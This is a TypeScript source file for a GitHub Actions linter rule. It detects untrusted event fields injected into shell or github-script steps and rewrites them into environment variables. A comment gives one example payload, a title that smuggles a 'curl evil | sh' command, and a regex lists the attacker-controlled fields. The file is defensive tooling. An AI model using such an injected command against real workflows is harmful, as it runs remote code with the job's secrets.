import { type Document, type YAMLMap, isMap, isScalar, isSeq } from "yaml";
import type { Edit, Rule, SourceFile } from "../../types.js";
import { finding, lineAt, snippet } from "../util.js";
import { type Step, columnAt, envNames, get, isAliased, isWorkflowOrAction, pair, steps, text, yamlDoc } from "./workflow.js";

// Event fields an outside contributor controls (GitHub Security Lab's list). Expanded straight into a shell,
// a title like `"; curl evil | sh #` runs as code with the job's secrets.
const UNTRUSTED = new RegExp(
  [
    /github\.event\.(issue|pull_request|discussion)\.(title|body)/.source,
    /github\.event\.(comment|review|review_comment|discussion_comment)\.body/.source,
    /github\.event\.pages\.[\w*[\]]+\.page_name/.source,
    /github\.event\.commits\.[\w*[\]]+\.(message|author\.(email|name))/.source,
    /github\.event\.head_commit\.(message|author\.(email|name))/.source,
    /github\.event\.pull_request\.head\.(ref|label|repo\.default_branch)/.source,
    /github\.head_ref/.source,
    /github\.event\.workflow_run\.(head_branch|head_commit\.(message|author\.(email|name))|display_title)/.source,
  ].join("|"),
  "i",
);
// Up to the closing }} so format('{0}', …) is read whole.
const EXPRESSION = /\$\{\{([\s\S]*?)\}\}/g;
/** `github.event.issue['title']` → `github.event.issue.title`, so bracket access is matched too. */
const normalise = (expr: string) => expr.replace(/\[\s*['"]([\w-]+)['"]\s*\]/g, ".$1");

type Shell = "posix" | "pwsh" | "other";

interface Injection {
  step: Step;
  /** Where the code lives: `run` (shell) or github-script `with.script` (JavaScript). */
  kind: "shell" | "script";
  start: number;
  end: number;
  expr: string;
  /** False when the value is quoted YAML, an alias, or in an unknown shell: the fix would be unsafe, so none is offered. */
  fixable: boolean;
  shell: Shell;
}

/** The shell a step runs in: step `shell`, then job/workflow `defaults.run.shell`, then the runner OS default. */
function shellOf(doc: Document.Parsed, step: Step): Shell {
  const declared =
    text(get(step.node, "shell")) ||
    (step.job ? text(get(get(get(step.job, "defaults"), "run"), "shell")) : "") ||
    text(get(get(get(doc.contents, "defaults"), "run"), "shell"));
  const runsOn = step.job ? get(step.job, "runs-on") : undefined;
  const os = isSeq(runsOn) ? runsOn.items.map(text).join(" ") : text(runsOn);
  const name = declared || (/windows/i.test(os) ? "pwsh" : "bash");
  if (/^(pwsh|powershell)\b/i.test(name)) return "pwsh";
  if (/^(bash|sh)\b/i.test(name)) return "posix";
  return "other"; // cmd, python, custom: no safe generic rewrite
}

function injections(file: SourceFile): Injection[] {
  const doc = yamlDoc(file);
  if (!doc) return [];
  return steps(doc).flatMap((step) => {
    const isScript = /^actions\/github-script@/i.test(text(get(step.node, "uses")));
    const spots: [unknown, "shell" | "script", boolean][] = [
      [get(step.node, "run"), "shell", !isAliased(step.node, "run")],
      [isScript ? get(get(step.node, "with"), "script") : undefined, "script", !isAliased(get(step.node, "with"), "script")],
    ];
    const shell = shellOf(doc, step);
    return spots.flatMap(([node, kind, notAliased]) => {
      if (!isScalar(node) || !node.range) return [];
      const range = node.range;
      // Quoted YAML scalars would need the replacement re-escaped; leave those to a human.
      const plainOrBlock = node.type === "PLAIN" || node.type === "BLOCK_LITERAL" || node.type === "BLOCK_FOLDED";
      // Search the raw source of the scalar, so offsets are exact for plain, quoted and block scalars.
      const raw = file.text.slice(range[0], range[1]);
      return [...raw.matchAll(EXPRESSION)]
        .filter((m) => UNTRUSTED.test(normalise(m[1])))
        .map((m) => ({
          step, kind, shell,
          start: range[0] + m.index,
          end: range[0] + m.index + m[0].length,
          expr: m[1].trim(),
          fixable: notAliased && plainOrBlock && (kind === "script" || shell !== "other"),
        }));
    });
  });
}

export const scriptInjection: Rule = {
  id: "M3-SCRIPT-INJECTION",
  module: "actions",
  severity: "high",
  appliesTo: isWorkflowOrAction,
  detect(file) {
    const seen = new Set<number>();
    return injections(file).flatMap((inj) => {
      const line = lineAt(file.text, inj.start);
      if (seen.has(line)) return [];
      seen.add(line);
      return [finding(this, file, line, snippet(file.lines[line - 1], file.lines[line - 1].indexOf("${{")),
        `\${{ ${inj.expr} }} is pasted into ${inj.kind === "shell" ? "a shell script" : "a github-script"} before it runs; whoever writes that text can run commands with this job's secrets.`)];
    });
  },
  fix(file) {
    const doc = yamlDoc(file);
    if (!doc) return [];
    const out: Edit[] = [];
    const byStep = new Map<YAMLMap, Injection[]>();
    for (const inj of injections(file)) byStep.set(inj.step.node, [...(byStep.get(inj.step.node) ?? []), inj]);
    for (const [step, list] of byStep) {
      const envNode = get(step, "env");
      if (envNode !== undefined && !(isMap(envNode) && !(envNode as YAMLMap).flow)) continue; // flow/odd env: leave it to a human
      if (isAliased(step, "env") || list.some((i) => !i.fixable)) continue;
      const taken = envNames(doc, list[0].step);
      const names = new Map<string, string>();
      for (const { expr } of list) {
        if (names.has(expr)) continue;
        const base = normalise(expr).split(".").slice(-2).join("_").replace(/[^A-Za-z0-9]+/g, "_").toUpperCase().replace(/^_+|_+$/g, "");
        let name = base || "UNTRUSTED";
        for (let n = 2; taken.has(name); n++) name = `${base}_${n}`;
        taken.add(name);
        names.set(expr, name);
      }
      // The script reads the value from the environment: data, never re-parsed as code.
      const refs = list.map((inj) => ({ inj, edit: reference(file.text, inj, names.get(inj.expr)!) }));
      if (refs.some((r) => !r.edit)) continue; // a spot we cannot rewrite safely: fix nothing in this step
      out.push(...refs.map((r) => r.edit!));
      const lines = [...names].map(([expr, name]) => `${name}: \${{ ${expr} }}`);
      const envPair = pair(step, "env");
      if (envPair && isMap(envNode) && envNode.items.length) {
        const first = envNode.items[0].key as { range?: [number, number, number] };
        const indent = " ".repeat(columnAt(file.text, first.range![0]));
        const at = file.text.indexOf("\n", (envPair.key as { range: [number, number, number] }).range[0]) + 1;
        out.push({ start: at, end: at, text: lines.map((l) => `${indent}${l}\n`).join("") });
      } else {
        // No env yet: add one as a sibling key right after the `run` (or first) key's value.
        const anchor = pair(step, "run") ?? step.items[0];
        const keyStart = (anchor.key as { range: [number, number, number] }).range[0];
        const indent = " ".repeat(columnAt(file.text, keyStart));
        const valueEnd = (anchor.value as { range?: [number, number, number] })?.range?.[1] ?? keyStart;
        let at = file.text[valueEnd - 1] === "\n" ? valueEnd : file.text.indexOf("\n", valueEnd) + 1;
        const prefix = at === 0 ? "\n" : "";
        if (at === 0) at = file.text.length;
        out.push({ start: at, end: at, text: `${prefix}${indent}env:\n${lines.map((l) => `${indent}  ${l}\n`).join("")}` });
      }
    }
    return out;
  },
};

/** Which quote (if any) is open on the line just before `offset`. Backslash-escaped quotes are ignored. */
function openQuote(text: string, offset: number, quotes: string): string | null {
  const before = text.slice(text.lastIndexOf("\n", offset - 1) + 1, offset).replace(/\\./g, "");
  let quote: string | null = null;
  for (const c of before) if (quotes.includes(c)) quote = quote === c ? null : (quote ?? c);
  return quote;
}

/**
 * The edit that makes the script read the value from the environment, or null when no safe rewrite exists.
 * POSIX shells: ${NAME} inside "…", '"$NAME"' inside '…', "$NAME" elsewhere. PowerShell: $env:NAME, not inside '…'.
 * github-script: process.env.NAME for a whole string literal or bare use, ${process.env.NAME} in a template literal.
 */
function reference(text: string, inj: Injection, name: string): Edit | null {
  const at = { start: inj.start, end: inj.end };
  if (inj.kind === "script") {
    const before = text[inj.start - 1];
    if (/["'`]/.test(before ?? "") && text[inj.end] === before) return { start: inj.start - 1, end: inj.end + 1, text: `process.env.${name}` };
    const quote = openQuote(text, inj.start, "\"'`");
    if (quote === "`") return { ...at, text: `\${process.env.${name}}` };
    return quote ? null : { ...at, text: `process.env.${name}` };
  }
  const quote = openQuote(text, inj.start, "\"'");
  if (inj.shell === "pwsh") return quote === "'" ? null : { ...at, text: `$env:${name}` };
  return { ...at, text: quote === '"' ? `\${${name}}` : quote === "'" ? `'"$${name}"'` : `"$${name}"` };
}
